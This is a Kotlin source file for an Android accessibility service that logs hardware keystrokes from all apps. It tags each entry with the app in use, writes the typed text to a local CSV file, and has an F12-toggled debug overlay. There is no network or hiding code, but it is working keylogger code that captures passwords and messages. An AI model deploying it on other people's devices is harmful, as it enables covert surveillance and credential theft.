package com.keytee

import android.accessibilityservice.AccessibilityService
import android.view.KeyEvent
import android.view.accessibility.AccessibilityEvent
import java.io.File
import java.io.FileOutputStream

import android.view.WindowManager
import android.graphics.PixelFormat
import android.view.Gravity
import android.widget.TextView
import android.graphics.Color
import android.content.Context
import android.os.Build

class KeyLogService : AccessibilityService() {

    private val LOG_FILENAME = "key_events.csv" // Changed to CSV
    private lateinit var logFile: File
    
    // Buffering
    private val textBuffer = StringBuilder()
    private var currentPackage = "unknown"
    private var bufferStartTime = System.currentTimeMillis()

    // Debug Overlay
    private var windowManager: WindowManager? = null
    private var overlayView: TextView? = null
    private var isOverlayEnabled = false

    override fun onServiceConnected() {
        super.onServiceConnected()
        logFile = File(filesDir, LOG_FILENAME)
        // Write CSV Header if file is new
        if (!logFile.exists() || logFile.length() == 0L) {
            appendLog("timestamp,package,content\n")
        }
        appendLog("${System.currentTimeMillis()},SYSTEM,SERVICE_STARTED\n")
        
        windowManager = getSystemService(Context.WINDOW_SERVICE) as WindowManager
    }

    private fun toggleOverlay() {
        if (isOverlayEnabled) {
            removeOverlay()
            isOverlayEnabled = false
        } else {
            createOverlay()
            isOverlayEnabled = true
            updateOverlayText() // Show current buffer immediately
        }
    }

    private fun createOverlay() {
        if (overlayView != null) return

        val params = WindowManager.LayoutParams(
            WindowManager.LayoutParams.WRAP_CONTENT,
            WindowManager.LayoutParams.WRAP_CONTENT,
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) 
                WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY 
            else 
                WindowManager.LayoutParams.TYPE_PHONE,
            WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE or 
            WindowManager.LayoutParams.FLAG_NOT_TOUCH_MODAL or
            WindowManager.LayoutParams.FLAG_WATCH_OUTSIDE_TOUCH,
            PixelFormat.TRANSLUCENT
        )

        params.gravity = Gravity.BOTTOM or Gravity.START
        params.x = 20
        params.y = 100 // Offset from bottom

        overlayView = TextView(this).apply {
            text = "[Debug Buffer]"
            textSize = 16f
            setTextColor(Color.GREEN)
            setBackgroundColor(Color.argb(200, 0, 0, 0)) // Semi-transparent black
            setPadding(20, 10, 20, 10)
        }

        try {
            windowManager?.addView(overlayView, params)
        } catch (e: Exception) {
            // Permission might not be granted
            e.printStackTrace()
        }
    }

    private fun removeOverlay() {
        if (overlayView != null) {
            try {
                windowManager?.removeView(overlayView)
            } catch (e: Exception) {
                e.printStackTrace()
            }
            overlayView = null
        }
    }

    private fun updateOverlayText() {
        if (isOverlayEnabled && overlayView != null) {
            val text = if (textBuffer.isEmpty()) "[Empty]" else textBuffer.toString()
            // Must run on UI thread if we were not already (AccessibilityService runs on main thread usually)
            overlayView?.text = text
        }
    }

    override fun onKeyEvent(event: KeyEvent?): Boolean {
        event?.let {
            if (it.action == KeyEvent.ACTION_UP) {
                val code = it.keyCode
                
                // Handle Logic
                when (code) {
                    KeyEvent.KEYCODE_F12 -> {
                        toggleOverlay()
                        return true // Consume F12
                    }
                    KeyEvent.KEYCODE_ENTER -> {
                        // Commit the buffer
                        flushBuffer()
                    }
                    KeyEvent.KEYCODE_DEL -> {
                        textBuffer.append("[BS]")
                    }
                    KeyEvent.KEYCODE_DPAD_LEFT -> {
                        textBuffer.append("[L]")
                    }
                    KeyEvent.KEYCODE_DPAD_RIGHT -> {
                        textBuffer.append("[R]")
                    }
                    KeyEvent.KEYCODE_DPAD_UP -> {
                        textBuffer.append("[U]")
                    }
                    KeyEvent.KEYCODE_DPAD_DOWN -> {
                        textBuffer.append("[D]")
                    }
                    else -> {
                        // Use getUnicodeChar to handle Shift/Caps state correctly
                        val unicode = it.getUnicodeChar(it.metaState)
                        if (unicode != 0) {
                             textBuffer.append(unicode.toChar())
                        }
                    }
                }
                // Update overlay after any key press
                updateOverlayText()
            }
        }
        return false 
    }

    private fun flushBuffer() {
        if (textBuffer.isNotEmpty()) {
            // Format: Timestamp, Package, "Content"
            // We use quotes around content to handle commas inside the text
            val content = textBuffer.toString().replace("\"", "\"\"") // Escape quotes
            val entry = "$bufferStartTime,$currentPackage,\"$content\"\n"
            appendLog(entry)
            
            // Reset
            textBuffer.clear()
            bufferStartTime = System.currentTimeMillis()
            updateOverlayText()
        }
    }

    // Detect App Switching
    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        event?.let {
            if (it.eventType == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
                val newPackage = it.packageName?.toString() ?: "unknown"
                if (newPackage != currentPackage) {
                    // Flush previous app's buffer before switching
                    flushBuffer()
                    currentPackage = newPackage
                    // Update time for the new context
                    bufferStartTime = System.currentTimeMillis()
                }
            }
        }
    }

    private fun appendLog(text: String) {
        try {
            FileOutputStream(logFile, true).use { stream ->
                stream.write(text.toByteArray())
            }
        } catch (e: Exception) {
            e.printStackTrace()
        }
    }

    override fun onInterrupt() {
        flushBuffer()
    }
}